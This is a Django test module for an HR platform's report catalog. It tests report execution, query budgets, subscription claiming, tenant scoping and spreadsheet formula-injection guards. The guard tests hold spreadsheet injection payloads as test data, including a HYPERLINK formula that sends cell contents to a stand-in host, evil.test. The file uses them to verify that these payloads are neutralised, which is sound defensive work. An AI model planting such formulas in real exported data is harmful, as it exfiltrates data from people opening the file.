"""
Database-backed execution tests for the standard report catalog.

Every other report test module is a ``SimpleTestCase``, which forbids DB
access -- so until this file existed no registered report was ever actually
*run*. The registry tests assert reports are declared; these assert they
execute against real rows and return a well-formed payload.

The fixture is deliberately small (two companies, a handful of employees and
a few rows per domain). The goal is exercising every query path, not
realistic volume.
"""

from __future__ import annotations

from datetime import date, timedelta

from django.apps import apps
from django.contrib.auth.models import Permission
from django.test import TestCase

from horilla.testkit.company import clear_selected_company
from horilla.testkit.factories import (
    get_hired_stage,
    make_attendance,
    make_available_leave,
    make_candidate,
    make_company,
    make_contract,
    make_employee,
    make_leave_request,
    make_leave_type,
    make_payslip,
    make_recruitment,
    make_resignation,
    make_stage,
    make_user,
)

# Reports are executed across this grid; each combination is a distinct set of
# date-boundary and queryset-filter paths.
PERIOD_PRESETS = ("this_month", "ytd", "all_time")
EMPLOYMENT_STATUSES = ("active", "all")


class StandardReportExecutionTests(TestCase):
    """Run every registered report and assert the payload contract holds."""

    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401  (registers the catalog)

        cls.today = date.today()
        cls.company = make_company("Alpha Corp")
        cls.other_company = make_company("Beta Corp", hq=False)

        # Two active employees in the primary company, one terminated, and one
        # in a second company so cross-tenant leakage is detectable.
        # date_joining matters: joiners/leavers, tenure and the 90-day
        # attrition cohort all read it, and a null makes an employee
        # invisible to them.
        cls.emp_a = make_employee(
            company=cls.company,
            email="a@test.horilla",
            first_name="Ann",
            date_joining=cls.today - timedelta(days=400),
        )
        cls.emp_b = make_employee(
            company=cls.company,
            email="b@test.horilla",
            first_name="Bob",
            date_joining=cls.today - timedelta(days=20),
        )
        cls.emp_left = make_employee(
            company=cls.company,
            email="c@test.horilla",
            first_name="Cara",
            date_joining=cls.today - timedelta(days=40),
        )
        cls.emp_left.is_active = False
        cls.emp_left.save(update_fields=["is_active"])
        cls.emp_other = make_employee(
            company=cls.other_company, email="d@test.horilla", first_name="Dan"
        )

        cls._seed_exits()
        cls._seed_time_and_leave()
        cls._seed_payroll()
        cls._seed_talent()

    @classmethod
    def _seed_exits(cls):
        """An approved resignation -- the source report.metrics._exits reads.

        Without this every exit-shaped report and drill-down runs against an
        empty population and their assertions pass vacuously.
        """
        if not apps.is_installed("offboarding"):
            return
        make_resignation(
            employee=cls.emp_left,
            planned_to_leave_on=cls.today - timedelta(days=5),
        )

    @classmethod
    def _seed_time_and_leave(cls):
        if apps.is_installed("attendance"):
            # 1h45m of overtime twice over -- the pair that used to total
            # 2.90 hours instead of 3.50 in the pivot explorer.
            for offset in (1, 2):
                make_attendance(
                    employee=cls.emp_a,
                    attendance_date=cls.today - timedelta(days=offset),
                    overtime_second=6300,
                )
            make_attendance(
                employee=cls.emp_b,
                attendance_date=cls.today - timedelta(days=1),
            )
        if apps.is_installed("leave"):
            cls.leave_type = make_leave_type()
            make_available_leave(employee=cls.emp_a, leave_type=cls.leave_type)
            make_leave_request(
                employee=cls.emp_a,
                leave_type=cls.leave_type,
                start_date=cls.today - timedelta(days=3),
                end_date=cls.today - timedelta(days=3),
                status="approved",
            )
            # A non-approved row: metrics that count only approved leave must
            # not pick this up.
            make_leave_request(
                employee=cls.emp_b,
                leave_type=cls.leave_type,
                start_date=cls.today - timedelta(days=2),
                end_date=cls.today - timedelta(days=2),
                status="requested",
            )

    @classmethod
    def _seed_payroll(cls):
        if not apps.is_installed("payroll"):
            return
        period_start = cls.today.replace(day=1)
        make_payslip(
            employee=cls.emp_a,
            start_date=period_start,
            end_date=cls.today,
        )
        make_payslip(
            employee=cls.emp_b,
            start_date=period_start,
            end_date=cls.today,
            gross_pay=7000,
            net_pay=5600,
        )
        make_contract(
            employee=cls.emp_a,
            start_date=cls.today - timedelta(days=365),
            end_date=cls.today + timedelta(days=30),
        )

    @classmethod
    def _seed_talent(cls):
        if not apps.is_installed("recruitment"):
            return
        cls.recruitment = make_recruitment(company=cls.company)
        cls.stage = make_stage(recruitment=cls.recruitment)
        make_candidate(
            recruitment=cls.recruitment,
            stage=cls.stage,
            email="cand1@test.horilla",
        )
        # Candidate.save() derives `hired` from the stage's stage_type, so a
        # hired candidate has to sit on the real hired stage rather than
        # carrying the flag alone.
        hired_stage = get_hired_stage(recruitment=cls.recruitment) or cls.stage
        make_candidate(
            recruitment=cls.recruitment,
            stage=hired_stage,
            email="cand2@test.horilla",
            name="Hired Candidate",
            hired=True,
        )

    def setUp(self):
        # Reports read the selected company from a ContextVar; leaving one set
        # would silently scope (or unscope) every assertion below.
        clear_selected_company()

    # -- helpers ---------------------------------------------------------

    def _filters(self, preset="this_month", employment_status="active"):
        from report.engine import ReportFilters, resolve_period_preset

        from_date, to_date = resolve_period_preset(preset, self.today)
        return ReportFilters(
            from_date=from_date,
            to_date=to_date,
            period_preset=preset,
            employment_status=employment_status,
        )

    def _assert_payload_shape(self, slug, payload):
        """The contract every report renderer and exporter relies on."""
        self.assertIsInstance(payload, dict)
        self.assertEqual(payload.get("slug"), slug)
        self.assertTrue(payload.get("title"), f"{slug} has no title")
        self.assertIn("period", payload)

        kpis = payload.get("kpis")
        self.assertIsInstance(kpis, list, f"{slug} kpis must be a list")
        for kpi in kpis:
            self.assertIn("label", kpi, f"{slug} kpi missing label: {kpi}")
            # A None value renders as an empty card and breaks the exporters'
            # number formatting -- catch it here rather than in a PDF.
            self.assertIsNotNone(
                kpi.get("value"), f"{slug} kpi '{kpi.get('label')}' value is None"
            )

        table = payload.get("table")
        if table:
            columns = table.get("columns") or []
            self.assertTrue(
                all(c.get("key") for c in columns),
                f"{slug} has a table column with no key",
            )
            keys = {c["key"] for c in columns}
            for row in table.get("rows") or []:
                self.assertIsInstance(row, dict)
                # Rows are looked up by column key in both the UI and the
                # exporters; a missing key silently exports as blank.
                missing = keys - set(row.keys())
                self.assertFalse(
                    missing, f"{slug} row missing column keys {sorted(missing)}"
                )

    # -- tests -----------------------------------------------------------

    def test_every_registered_report_executes(self):
        """The gap this file exists to close.

        ``run_report`` was previously only ever called on synthetic fixture
        reports, so a real report could raise on real data and CI stayed
        green.
        """
        from report.registry import list_reports, run_report

        definitions = list_reports()
        self.assertGreater(len(definitions), 25, "catalog looks unregistered")

        for definition in definitions:
            for preset in PERIOD_PRESETS:
                for status in EMPLOYMENT_STATUSES:
                    with self.subTest(
                        slug=definition.slug, preset=preset, status=status
                    ):
                        payload = run_report(
                            definition.slug,
                            self._filters(preset=preset, employment_status=status),
                        )
                        self._assert_payload_shape(definition.slug, payload)

    def test_every_report_executes_with_period_compare(self):
        """The compare path runs each report's query set a second time."""
        from report.registry import list_reports, run_report

        for definition in list_reports():
            with self.subTest(slug=definition.slug):
                filters = self._filters()
                filters.compare_preset = "prior_period"
                payload = run_report(definition.slug, filters)
                self._assert_payload_shape(definition.slug, payload)

    def test_every_drilldown_returns_rows_payload(self):
        """Drill-downs are separate queries and can regress independently."""
        from report.registry import list_reports, run_drilldown

        checked = 0
        for definition in list_reports():
            if not definition.drilldown_fn:
                continue
            with self.subTest(slug=definition.slug):
                result = run_drilldown(definition.slug, self._filters(), {})
                self.assertIsInstance(result, dict)
                self.assertIn("rows", result)
                self.assertIsInstance(result["rows"], list)
                checked += 1
        self.assertGreater(checked, 0, "no drilldowns exercised")

    # Drill-downs that need no dimension argument to return their population.
    # The dimension-keyed ones (workforce-composition, payslip-register,
    # recruitment-funnel) correctly answer "Missing dimension value." when
    # called bare, so they are exercised separately below.
    UNKEYED_DRILLDOWNS = (
        "exit-analysis",
        "joiners-leavers",
        "new-hire-90-day-attrition",
        "turnover-attrition",
        "leave-liability",
        "overtime-analysis",
    )

    def test_drilldowns_actually_return_rows(self):
        """The shape assertions above pass just as happily on empty payloads.

        Every drill-down in this suite returned zero rows once while the test
        stayed green -- the fixture simply had no exits, no joining dates and
        no overtime. Assert real rows so a drill-down that silently stops
        matching is caught.
        """
        from report.registry import get_report, run_drilldown

        for slug in self.UNKEYED_DRILLDOWNS:
            if get_report(slug) is None:
                continue
            with self.subTest(slug=slug):
                result = run_drilldown(slug, self._filters(preset="all_time"), {})
                self.assertTrue(
                    result.get("rows"),
                    f"{slug} drill-down returned no rows: "
                    f"{result.get('message') or 'no message'}",
                )
                self.assertTrue(
                    result.get("columns"), f"{slug} returned rows but no columns"
                )
                # Every row must carry all declared column keys, same
                # contract the report tables hold to.
                keys = {c["key"] for c in result["columns"]}
                for row in result["rows"]:
                    missing = keys - set(row.keys())
                    self.assertFalse(
                        missing, f"{slug} row missing keys {sorted(missing)}"
                    )

    def test_named_overtime_rows_stay_behind_the_privacy_gate(self):
        """Drilling in must not become a way to rebuild the named breakdown
        the report deliberately withholds (report/metrics/_privacy.py)."""
        from report.registry import run_drilldown

        result = run_drilldown(
            "overtime-analysis", self._filters(preset="all_time"), {}
        )
        # No request on the filters -> no include_names flag -> aggregates.
        column_keys = {c["key"] for c in result.get("columns") or []}
        self.assertNotIn("employee", column_keys)
        self.assertIn("department", column_keys)

    def test_reports_export_to_xlsx_and_csv(self):
        """Export the real payloads, not hand-written fixtures."""
        import io

        import openpyxl

        from report.export import export_csv, export_xlsx
        from report.registry import list_reports, run_report

        for definition in list_reports()[:8]:
            with self.subTest(slug=definition.slug):
                payload = run_report(definition.slug, self._filters())
                xlsx = export_xlsx(payload, f"{definition.slug}.xlsx", meta={})
                self.assertTrue(xlsx.content)
                wb = openpyxl.load_workbook(io.BytesIO(xlsx.content))
                self.assertIn("Cover", wb.sheetnames)
                csv_response = export_csv(payload, f"{definition.slug}.csv")
                self.assertTrue(csv_response.content)


class ReportQueryBudgetTests(TestCase):
    """
    A ceiling on queries per report, so a new N+1 shows up as a failing test
    rather than a slow page.

    The bound is deliberately generous -- this guards against a per-row query
    creeping in, not against every extra join. Reports that legitimately need
    more can be listed in ``ALLOWANCES`` with a note.
    """

    # Reports whose current implementation exceeds the default ceiling.
    # Each entry is a standing invitation to optimise, not an endorsement.
    # Measured with the six-employee fixture below; bounds are set just above
    # the current count so a per-row query creeping in trips the test.
    ALLOWANCES = {
        # Iterates the exit list twice, issuing a per-exit work-info query
        # (report/metrics/workforce.py). Currently 33.
        "turnover-attrition": 45,
        # Six monthly windows, each running its own attendance/leave
        # aggregate. Currently 25.
        "absenteeism-rate": 35,
    }
    DEFAULT_BUDGET = 20

    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401

        cls.today = date.today()
        cls.company = make_company("Budget Corp")
        # Enough employees that a per-employee query is visible above the
        # fixed cost of the report itself.
        cls.employees = [
            make_employee(
                company=cls.company,
                email=f"budget{i}@test.horilla",
                first_name=f"Emp{i}",
            )
            for i in range(6)
        ]

    def setUp(self):
        clear_selected_company()

    def test_no_report_exceeds_its_query_budget(self):
        from django.db import connection
        from django.test.utils import CaptureQueriesContext

        from report.engine import ReportFilters, resolve_period_preset
        from report.registry import list_reports, run_report

        from_date, to_date = resolve_period_preset("this_month", self.today)
        overruns = []
        for definition in list_reports():
            budget = self.ALLOWANCES.get(definition.slug, self.DEFAULT_BUDGET)
            filters = ReportFilters(
                from_date=from_date,
                to_date=to_date,
                period_preset="this_month",
            )
            with CaptureQueriesContext(connection) as ctx:
                run_report(definition.slug, filters)
            if len(ctx) > budget:
                overruns.append(f"{definition.slug}: {len(ctx)} > {budget}")
        self.assertFalse(
            overruns,
            "Reports exceeded their query budget (likely a new N+1):\n"
            + "\n".join(overruns),
        )


class SubscriptionClaimTests(TestCase):
    """
    report/scheduler.py runs an in-process scheduler, so with N gunicorn
    workers there are N pollers. Delivery has to be claimed atomically or
    every worker sends the same subscription.
    """

    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401

        cls.company = make_company("Claim Corp")
        cls.employee = make_employee(
            company=cls.company, email="claim@test.horilla", first_name="Claim"
        )
        # The owner has to clear both the view and export permission gates,
        # or delivery exits before ever reaching the claim.
        cls.owner = make_user("claim-owner", is_superuser=True)

    def setUp(self):
        clear_selected_company()

    def _mail_configured(self):
        """Delivery bails at mail_unconfigured before reaching the claim when
        no SMTP sender is set, which is the case in tests."""
        from unittest.mock import patch

        return patch(
            "report.delivery.ConfiguredEmailBackend.dynamic_from_email_with_display_name",
            new_callable=lambda: property(lambda self: "reports@test.horilla"),
            create=True,
        )

    def _subscription(self, recipients_employees=None, **overrides):
        from report.models import ReportSubscription

        defaults = {
            "report_slug": "workforce-composition",
            "name": "Weekly workforce",
            "frequency": "weekly",
            "last_run_at": None,
            "owner": self.owner,
        }
        defaults.update(overrides)
        subscription = ReportSubscription.objects.create(**defaults)
        subscription.recipients_employees.set(
            recipients_employees
            if recipients_employees is not None
            else [self.employee]
        )
        return subscription

    def test_second_worker_does_not_resend(self):
        """Two pollers, one due subscription -> one claim wins."""
        from unittest.mock import patch

        from report.delivery import deliver_subscription
        from report.models import ReportSubscription

        sub = self._subscription()
        # Two in-memory handles on the same row, as two worker processes
        # would each have after their own queryset read.
        first = ReportSubscription.objects.get(pk=sub.pk)
        second = ReportSubscription.objects.get(pk=sub.pk)

        # A successful send is required for the claim to stick: a failed
        # delivery deliberately releases it so the next poll retries.
        with (
            self._mail_configured(),
            patch("report.delivery.EmailMessage.send", return_value=1),
        ):
            result_a = deliver_subscription(first)
            result_b = deliver_subscription(second)

        # Exactly one worker delivers; the loser is turned away by the claim.
        self.assertTrue(result_a.ok, result_a.detail)
        self.assertFalse(result_b.ok)
        self.assertEqual(result_b.status, "skipped")
        self.assertIn("claimed", result_b.detail.lower())

    def test_claim_is_released_when_delivery_fails(self):
        """A failed send must not consume the whole interval."""
        from unittest.mock import patch

        from report.delivery import deliver_subscription
        from report.models import ReportSubscription

        sub = self._subscription()
        with (
            self._mail_configured(),
            patch("report.delivery.run_report", side_effect=RuntimeError("boom")),
        ):
            result = deliver_subscription(ReportSubscription.objects.get(pk=sub.pk))
        self.assertFalse(result.ok)
        sub.refresh_from_db()
        # Back to unclaimed, so the next poll retries.
        self.assertIsNone(sub.last_run_at)

    def test_forced_run_bypasses_the_claim(self):
        """Run-now from the UI must work even when not due."""
        from django.utils import timezone

        from report.delivery import deliver_subscription
        from report.models import ReportSubscription

        sub = self._subscription(last_run_at=timezone.now())
        with self._mail_configured():
            result = deliver_subscription(
                ReportSubscription.objects.get(pk=sub.pk), force=True
            )
        # Not "skipped": force skips both the due check and the claim.
        self.assertNotEqual(result.status, "skipped")


class AsyncExportScopingTests(TestCase):
    """The export worker runs outside the request, so tenant scope and the
    concurrency ceiling both have to be explicit."""

    def test_queue_refuses_beyond_the_concurrency_limit(self):
        from report import async_export

        acquired = []
        try:
            for _ in range(async_export.MAX_CONCURRENT_EXPORTS):
                self.assertTrue(async_export._export_slots.acquire(blocking=False))
                acquired.append(True)
            with self.assertRaises(async_export.ExportQueueFull):
                async_export.queue_export_email(
                    user_id=1,
                    to_email="x@test.horilla",
                    slug="workforce-composition",
                    fmt="xlsx",
                    filters_dict={},
                    meta={},
                )
        finally:
            for _ in acquired:
                async_export._export_slots.release()

    def test_the_worker_runs_inside_the_selected_company(self):
        """The worker thread has no session and no ContextVar, so the company it
        is handed has to be restored before any query runs. Without that the
        emailed workbook spans every company while its letterhead names one."""
        from types import SimpleNamespace
        from unittest.mock import patch

        from horilla.horilla_middlewares import get_selected_company
        from report import async_export

        company = make_company("Async Scope Co")
        # The worker checks the user again, so the job needs a real one.
        from horilla.testkit import make_user

        owner = make_user("async_scope_owner", password="x", is_superuser=True)
        self.addCleanup(clear_selected_company)
        clear_selected_company()
        seen = {}

        class _InlineThread:
            """Run the worker on the calling thread so the test can observe it."""

            def __init__(self, target, **_kwargs):
                self._target = target

            def start(self):
                self._target()

        def fake_run_report(slug, filters):
            seen["selected"] = get_selected_company()
            seen["filters_company"] = getattr(filters, "company_id", None)
            return {"slug": slug, "title": "t", "kpis": [], "period": {}}

        no_mail_server = SimpleNamespace(dynamic_from_email_with_display_name="")
        with (
            patch.object(async_export.threading, "Thread", _InlineThread),
            patch("report.registry.run_report", fake_run_report),
            patch(
                "report.export.export_xlsx",
                return_value=SimpleNamespace(content=b"x"),
            ),
            patch("base.backends.ConfiguredEmailBackend", return_value=no_mail_server),
        ):
            async_export.queue_export_email(
                user_id=owner.id,
                to_email="x@test.horilla",
                slug="workforce-composition",
                fmt="xlsx",
                filters_dict={},
                meta={},
                company_id=company.id,
            )

        self.assertEqual(seen.get("selected"), company.id)
        self.assertEqual(seen.get("filters_company"), company.id)

    def test_view_passes_selected_company_to_the_worker(self):
        from unittest.mock import patch

        from django.test import RequestFactory

        from report.views.standard_reports import standard_report_export

        company = make_company("Export Pass Co")
        user = make_user("export_pass_admin", is_superuser=True)
        make_employee(
            company=company, email="export_pass_admin@test.horilla", user=user
        )

        def export_request(selected):
            request = RequestFactory().get(
                "/report/standard/workforce-composition/export/",
                {"async": "1", "format": "xlsx"},
            )
            request.user = user
            request.session = {"selected_company": selected}
            return request

        for selected, expected in ((str(company.id), company.id), ("all", None)):
            with self.subTest(selected=selected):
                with patch("report.async_export.queue_export_email") as queue:
                    response = standard_report_export(
                        export_request(selected), "workforce-composition"
                    )
                self.assertEqual(response.status_code, 200, response.content)
                queue.assert_called_once()
                self.assertEqual(queue.call_args.kwargs["company_id"], expected)


class PivotTruncationDisclosureTests(TestCase):
    """
    pivot_limits caps a payload and reports it in a response header, but the
    explorer templates fetch with $.getJSON, which discards headers -- so a
    truncated pivot used to present a partial total as a complete one.
    """

    def test_response_carries_truncation_headers(self):
        from report.pivot_limits import pivot_json_with_meta

        rows = [{"n": i} for i in range(12)]
        response = pivot_json_with_meta(rows, limit=5)
        self.assertEqual(response["X-Horilla-Pivot-Truncated"], "1")
        self.assertEqual(response["X-Horilla-Pivot-Limit"], "5")

    def test_untruncated_response_sets_no_flag(self):
        from report.pivot_limits import pivot_json_with_meta

        response = pivot_json_with_meta([{"n": 1}], limit=5)
        self.assertIsNone(response.get("X-Horilla-Pivot-Truncated"))


class SharedFormulaGuardTests(TestCase):
    """
    Four separate spreadsheet writers exist in this repo and only
    report/export.py guarded its cells. They now share one guard.
    """

    def test_triggers_are_neutralized(self):
        from horilla.export_safety import neutralize_formula

        for payload in (
            '=HYPERLINK("http://evil.test","x")',
            "+1+1",
            "-1-1",
            "@SUM(A1:A9)",
            "\tinjected",
            "\rinjected",
            "\ninjected",
            # Unicode minus and dashes: rendered like a hyphen, and some
            # importers normalize them before evaluating.
            "−=1",
            "–=1",
        ):
            guarded = neutralize_formula(payload)
            self.assertTrue(guarded.startswith("'"), f"not neutralized: {payload!r}")

    def test_ordinary_text_and_numbers_pass_through(self):
        from horilla.export_safety import neutralize_formula, safe_cell

        self.assertEqual(neutralize_formula("Ann Smith"), "Ann Smith")
        self.assertEqual(neutralize_formula(""), "")
        # Real numeric types must keep their cell type, or the column loses
        # its number formatting and its totals.
        self.assertEqual(safe_cell(42), 42)
        self.assertEqual(safe_cell(3.5), 3.5)
        self.assertIs(safe_cell(True), True)
        self.assertEqual(safe_cell(None), "")

    def test_client_side_export_guard_mirrors_python(self):
        """The explorer builds xlsx in the browser from the DOM, bypassing
        every server-side guard."""
        from pathlib import Path

        from django.conf import settings

        base = Path(settings.BASE_DIR)
        script = (
            base / "report" / "static" / "report" / "js" / "pivot_safety.js"
        ).read_text(encoding="utf-8")
        self.assertIn("horillaSafeCell", script)

        for name in (
            "employee",
            "asset",
            "attendance",
            "leave",
            "payroll",
            "pms",
            "recruitment",
        ):
            markup = (
                base / "horilla_theme" / "templates" / "report" / f"{name}_report.html"
            ).read_text(encoding="utf-8")
            self.assertIn(
                "horillaSafeCell",
                markup,
                f"{name} pivot export writes cells unguarded",
            )


class SpreadsheetWritersNeutralizeFormulasTests(TestCase):
    """
    Each spreadsheet writer, driven with a formula payload in user-entered
    data. The shared guard is only worth anything if every writer actually
    passes its cells through it, so each is exercised end to end rather than
    inspected for the helper's name.
    """

    PAYLOAD = '=HYPERLINK("http://evil.test/?d="&A1,"x")'

    @classmethod
    def setUpTestData(cls):
        cls.company = make_company("Sink Co")
        cls.admin = make_user("sink_admin", password="secret123", is_superuser=True)
        make_employee(
            company=cls.company, email="sink_admin@test.horilla", user=cls.admin
        )
        cls.victim = make_employee(
            company=cls.company,
            email="sink_victim@test.horilla",
            first_name=cls.PAYLOAD,
            last_name="Victim",
        )

    def setUp(self):
        clear_selected_company()

    def _client(self):
        from django.test import Client

        client = Client()
        client.force_login(self.admin)
        session = client.session
        session["selected_company"] = "all"
        session.save()
        return client

    def _cells(self, workbook):
        return [
            cell.value
            for sheet in workbook.worksheets
            for row in sheet.iter_rows()
            for cell in row
            if isinstance(cell.value, str)
        ]

    def _assert_neutralized(self, cells):
        carrying = [c for c in cells if "HYPERLINK" in c]
        self.assertTrue(carrying, "the payload never reached the workbook")
        for value in carrying:
            self.assertTrue(
                value.startswith("'"), f"cell would execute when opened: {value!r}"
            )

    def _load(self, response):
        import io

        import openpyxl

        self.assertEqual(response.status_code, 200)
        return openpyxl.load_workbook(io.BytesIO(response.content))

    def test_quick_export_builder_guards_its_cells(self):
        from horilla_views.cbv_methods import export_xlsx

        response = export_xlsx(
            [{"name": self.PAYLOAD}], [("name", "Name")], file_name="sink"
        )
        self._assert_neutralized(self._cells(self._load(response)))

    def test_import_template_builder_guards_its_cells(self):
        from employee.models import Employee
        from horilla_views.cbv_methods import generate_import_excel

        workbook = generate_import_excel(
            Employee,
            ["employee_first_name"],
            queryset=Employee.objects.filter(pk=self.victim.pk),
        )
        self._assert_neutralized(self._cells(workbook))

    def test_list_view_quick_export_guards_its_cells(self):
        import json

        from django.urls import reverse

        client = self._client()
        response = client.post(
            reverse("export-list", kwargs={"short_id": "sink"})
            + "?model=employee.Employee",
            {
                "ids": json.dumps([self.victim.pk]),
                "columns": json.dumps([["First name", "employee_first_name"]]),
                "format": "xlsx",
            },
        )
        self._assert_neutralized(self._cells(self._load(response)))

    def test_model_export_guards_its_cells(self):
        import json

        from django.urls import reverse

        from attendance.models import Attendance
        from horilla.testkit.factories import make_attendance

        make_attendance(employee=self.victim, attendance_date=date.today())
        client = self._client()
        response = client.get(
            reverse("attendance-info-export"),
            {"ids": json.dumps(list(Attendance.objects.values_list("id", flat=True)))},
        )
        self._assert_neutralized(self._cells(self._load(response)))


class PeriodNoteDisclosureTests(TestCase):
    """
    turnover-attrition deliberately analyses a fixed rolling 6-month window
    and explains that in payload["period_note"]. The note was produced and
    never rendered -- one producer, zero consumers repo-wide -- so the number
    looked as though it had ignored the selected period for no reason.
    """

    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401

        cls.today = date.today()
        cls.company = make_company("Note Corp")
        make_employee(company=cls.company, email="note@test.horilla", first_name="Note")

    def setUp(self):
        clear_selected_company()

    def test_turnover_declares_its_own_window(self):
        from report.engine import ReportFilters, resolve_period_preset
        from report.registry import run_report

        # Ask for a single month; the report answers with its own window.
        from_date, to_date = resolve_period_preset("this_month", self.today)
        payload = run_report(
            "turnover-attrition",
            ReportFilters(
                from_date=from_date, to_date=to_date, period_preset="this_month"
            ),
        )
        self.assertEqual(payload["period"]["preset"], "rolling_6m")
        self.assertTrue(payload.get("period_note"))
        # The declared window must be wider than the month that was asked
        # for, or the override is not actually taking effect.
        self.assertLess(payload["period"]["from_date"], from_date.isoformat())


class AuditActivityScopingTests(TestCase):
    """
    auditlog.LogEntry is third-party: no company column, no
    HorillaCompanyManager. Unlike every other model the metrics layer
    touches, it returned every tenant's activity to any viewer.
    """

    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401

        cls.today = date.today()
        cls.company_a = make_company("Audit A")
        cls.company_b = make_company("Audit B", hq=False)
        cls.user_a = make_user("audit-a")
        cls.user_b = make_user("audit-b")
        cls.emp_a = make_employee(
            company=cls.company_a,
            email="aa@test.horilla",
            first_name="AuditA",
            user=cls.user_a,
        )
        cls.emp_b = make_employee(
            company=cls.company_b,
            email="bb@test.horilla",
            first_name="AuditB",
            user=cls.user_b,
        )

    def setUp(self):
        clear_selected_company()

    def _entries(self):
        """One log entry per company, attributed to that company's user."""
        from auditlog.models import LogEntry
        from django.contrib.contenttypes.models import ContentType

        ct = ContentType.objects.get_for_model(type(self.emp_a))
        for actor, obj in ((self.user_a, self.emp_a), (self.user_b, self.emp_b)):
            LogEntry.objects.create(
                content_type=ct,
                object_pk=str(obj.pk),
                object_repr=str(obj),
                action=1,
                actor=actor,
            )

    def test_scoped_to_the_selected_company(self):
        from report.engine import ReportFilters, resolve_period_preset
        from report.metrics.compliance import audit_activity

        self._entries()
        self.user_a.user_permissions.add(
            Permission.objects.get(
                content_type__app_label="horilla_audit", codename="view_audittag"
            )
        )
        from_date, to_date = resolve_period_preset("all_time", self.today)
        scoped = audit_activity(
            ReportFilters(
                from_date=from_date,
                to_date=to_date,
                period_preset="all_time",
                company_id=self.company_a.id,
                owner=type(self.user_a).objects.get(pk=self.user_a.pk),
            )
        )
        kpis = {str(k["label"]): k["value"] for k in scoped["kpis"]}
        # Company A's single entry, not both companies'.
        self.assertEqual(kpis.get("Log entries"), 1)

    def test_unscoped_request_still_returns_everything(self):
        """No company selected (superuser 'all') keeps tenant-wide view."""
        from report.engine import ReportFilters, resolve_period_preset
        from report.metrics.compliance import audit_activity

        self._entries()
        from_date, to_date = resolve_period_preset("all_time", self.today)

        owner = make_user("audit-owner", is_superuser=True)

        def entries(**kw):
            payload = audit_activity(
                ReportFilters(
                    owner=owner,
                    from_date=from_date,
                    to_date=to_date,
                    period_preset="all_time",
                    **kw,
                )
            )
            return {str(k["label"]): k["value"] for k in payload["kpis"]}["Log entries"]

        # Fixture setup itself writes audit rows, so compare the scoped and
        # unscoped views rather than asserting an absolute count.
        unscoped = entries()
        scoped_a = entries(company_id=self.company_a.id)
        scoped_b = entries(company_id=self.company_b.id)
        self.assertGreater(unscoped, scoped_a)
        self.assertGreater(unscoped, scoped_b)
        # Neither tenant sees the other's activity.
        self.assertGreaterEqual(scoped_a, 1)
        self.assertGreaterEqual(scoped_b, 1)


class MetricTruncationDisclosureTests(TestCase):
    """A KPI counting every match above a capped row list has to say so."""

    # document_expiry_aging lists at most 200 rows but counts every match.
    MATCHES = 205
    LISTED = 200
    OVERDUE = 105

    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401

        if not apps.is_installed("horilla_documents"):
            return
        from horilla_documents.models import Document

        cls.today = date.today()
        company = make_company("Truncation Co")
        employee = make_employee(company=company, email="trunc@test.horilla")
        Document.objects.bulk_create(
            [
                Document(
                    title=f"Passport {i:03d}",
                    employee_id=employee,
                    expiry_date=cls.today
                    + timedelta(days=-10 if i < cls.OVERDUE else 10),
                )
                for i in range(cls.MATCHES)
            ]
        )

    def setUp(self):
        if not apps.is_installed("horilla_documents"):
            self.skipTest("horilla_documents is not installed")
        clear_selected_company()

    def _payload(self):
        from report.engine import ReportFilters, resolve_period_preset
        from report.registry import run_report

        from_date, to_date = resolve_period_preset("all_time", self.today)
        return run_report(
            "document-expiry-aging",
            ReportFilters(
                from_date=from_date, to_date=to_date, period_preset="all_time"
            ),
        )

    def test_table_carries_truncation_flags(self):
        table = self._payload()["table"]
        self.assertEqual(len(table["rows"]), self.LISTED)
        self.assertIs(table["truncated"], True)
        self.assertEqual(table["total_rows"], self.MATCHES)

    def test_aging_buckets_count_every_match_not_just_listed_rows(self):
        """The buckets were built inside the row slice, so past the cap the
        KPI totals were wrong, not just the table."""
        payload = self._payload()
        kpis = {str(k["label"]): k["value"] for k in payload["kpis"]}
        self.assertEqual(kpis["Items tracked"], self.MATCHES)
        self.assertEqual(kpis["Overdue"], self.OVERDUE)
        self.assertEqual(sum(payload["charts"][0]["series"][0]["data"]), self.MATCHES)

    def test_excel_data_sheet_reports_a_sample_not_a_total(self):
        import io

        import openpyxl

        from report.export import export_xlsx

        workbook = openpyxl.load_workbook(
            io.BytesIO(export_xlsx(self._payload(), "x.xlsx", meta={}).content)
        )
        text = " ".join(
            str(cell.value)
            for row in workbook["Data"].iter_rows()
            for cell in row
            if cell.value is not None
        )
        self.assertIn(f"Rows: {self.LISTED} of {self.MATCHES} (sample)", text)

    def test_pdf_reports_the_real_total_not_the_listed_rows(self):
        from unittest.mock import patch

        from django.template.loader import render_to_string

        from report.export import export_pdf

        with patch(
            "django.template.loader.render_to_string", wraps=render_to_string
        ) as render:
            export_pdf(self._payload(), "x.pdf", meta={})
        context = render.call_args.args[1]
        self.assertIs(context["truncated"], True)
        self.assertEqual(context["total_rows"], self.MATCHES)
        self.assertEqual(context["shown_rows"], self.LISTED)

    def test_the_page_flags_a_truncated_table(self):
        """The one half that stays a source check: the notice is drawn by
        client-side JS in this template, which no Python test can execute."""
        from pathlib import Path

        from django.conf import settings

        markup = (
            Path(settings.BASE_DIR)
            / "horilla_theme"
            / "templates"
            / "report"
            / "standard_report.html"
        ).read_text(encoding="utf-8")
        self.assertIn("table.truncated", markup)


class SilentMetricFailureTests(TestCase):
    """A data source that fails silently shrinks the report into a smaller,
    apparently valid number with nothing logged."""

    def test_no_bare_pass_handlers_remain_in_metrics(self):
        from pathlib import Path

        from django.conf import settings

        metrics_dir = Path(settings.BASE_DIR) / "report" / "metrics"
        offenders = []
        for path in sorted(metrics_dir.glob("*.py")):
            lines = path.read_text(encoding="utf-8").splitlines()
            for idx, line in enumerate(lines[:-1]):
                if line.strip() == "except Exception:" and (
                    lines[idx + 1].strip() == "pass"
                ):
                    offenders.append(f"{path.name}:{idx + 1}")
        self.assertFalse(
            offenders,
            "silent exception handlers drop whole data sources: "
            + ", ".join(offenders),
        )


class CohortActiveFilterTests(TestCase):
    """
    Reports measuring what happened to leavers must not filter the cohort to
    active employees -- that removes exactly the population being counted.

    new-hire-90-day-attrition's numerator was structurally zero (its joiner
    cohort excluded anyone who had left), and quality-of-hire's retention
    rate was biased toward 100% for the same reason.
    """

